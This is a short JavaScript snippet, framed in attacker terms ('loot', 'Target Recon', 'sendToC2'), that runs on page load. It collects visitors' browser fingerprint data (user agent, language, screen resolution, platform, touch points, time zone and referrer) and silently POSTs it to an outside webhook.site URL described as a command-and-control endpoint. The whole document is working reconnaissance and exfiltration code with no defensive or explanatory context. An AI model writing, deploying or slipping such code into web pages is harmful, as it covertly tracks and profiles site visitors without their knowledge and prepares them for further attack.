async function collectLoot() {
    let loot = {
        userAgent: navigator.userAgent,
        language: navigator.language,
        screenResolution: window.screen.width + 'x' + window.screen.height,
        platform: navigator.platform,
        touchPoints: navigator.maxTouchPoints,
        timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        referrer: document.referrer
    };

    console.log(">>> [LOG] Target Recon Completed.");
    sendToC2(loot);
}

function sendToC2(data) {
    const WEBHOOK_URL = "https://webhook.site/14050d7a-a236-4a94-8187-92801f330c1b"; 

    fetch(WEBHOOK_URL, {
        method: 'POST',
        mode: 'no-cors', 
        body: JSON.stringify(data)
    }).then(() => {
        console.log(">>> [SUCCESS] Loot delivered.");
    });
}

window.onload = collectLoot;

